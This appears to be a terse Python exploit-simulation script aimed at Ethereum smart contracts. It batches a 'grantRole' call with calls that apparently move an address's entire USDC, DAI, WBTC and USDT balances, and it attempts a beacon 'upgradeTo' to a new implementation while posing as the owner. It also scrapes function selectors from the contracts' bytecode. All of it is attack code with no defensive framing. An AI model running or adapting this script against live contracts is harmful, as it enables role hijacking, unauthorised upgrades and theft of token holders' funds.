from h3 import *
A={'USDC':'0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48','DAI':'0x6b175474e89094c44da98b954eedeac495271d0f','WBTC':'0x2260fac5e5542a773aa44fbcfedf7c193bc2c599','USDT':'0xdac17f958d2ee523a2206206994597c13d831ec7'}
cs=[(E2,cd('grantRole(bytes32,address)',MG,P))]
for t in A.values():
    b=int(rpc('eth_call',[{'to':t,'data':'0x70a08231'+E2[2:].rjust(64,'0')},B])['result'],16); cs.append((E2,ex(E2,t,b))); print(t,b)
show('polygon erc20',multi(P,cs))
bc=f('c7b847bb'); a6=f('a69d9c4a'); show('beacon upgradeTo from its owner',multi(a6,[(bc,cd('upgradeTo(address)','0x026a877981588c909dfe9f7fb94ba58c7e03fe20'))]))
import re as R_
c=code(a6); print('a6 selectors',sorted(set(R_.findall(r'63([0-9a-f]{8})14',c)))[:60])
c=code('0x026a877981588c909dfe9f7fb94ba58c7e03fe20') if len(code('0x026a877981588c909dfe9f7fb94ba58c7e03fe20'))>4 else rpc('eth_getCode',['0x026a877981588c909dfe9f7fb94ba58c7e03fe20',B])['result']; print('vault selectors',sorted(set(R_.findall(r'63([0-9a-f]{8})14',c)))[:60])
